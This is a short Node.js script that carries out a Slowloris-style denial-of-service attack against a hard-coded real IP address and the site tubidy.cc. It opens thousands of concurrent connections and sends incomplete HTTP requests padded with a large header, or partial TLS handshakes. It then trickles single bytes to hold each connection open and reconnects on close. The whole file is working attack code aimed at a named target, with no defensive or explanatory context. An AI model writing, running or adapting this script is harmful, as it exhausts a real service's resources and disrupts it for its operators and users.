import net from 'node:net';
const port = Number(process.argv[2] || 80);
const conc = Number(process.argv[3] || 12000);
const host = '51.222.249.133';
const pad = 'A'.repeat(30000);
const init = Buffer.from('16030100ff010000fb0303' + '42'.repeat(20), 'hex');
function make(i) {
  const s = net.connect({ host, port, family: 4 });
  s.setNoDelay(true);
  let t = null;
  s.on('error', () => {});
  s.on('connect', () => {
    if (port === 443) s.write(init);
    else s.write('GET /?s=' + i + '-' + Math.random() + ' HTTP/1.1\r\nHost: tubidy.cc\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nX-Pad: ' + pad);
    t = setInterval(() => { try { s.write(port === 443 ? 'C' : 'a'); } catch (e) {} }, 10000);
  });
  s.on('close', () => { if (t) clearInterval(t); setTimeout(() => make(i), 100); });
}
for (let i = 0; i < conc; i++) make(i);
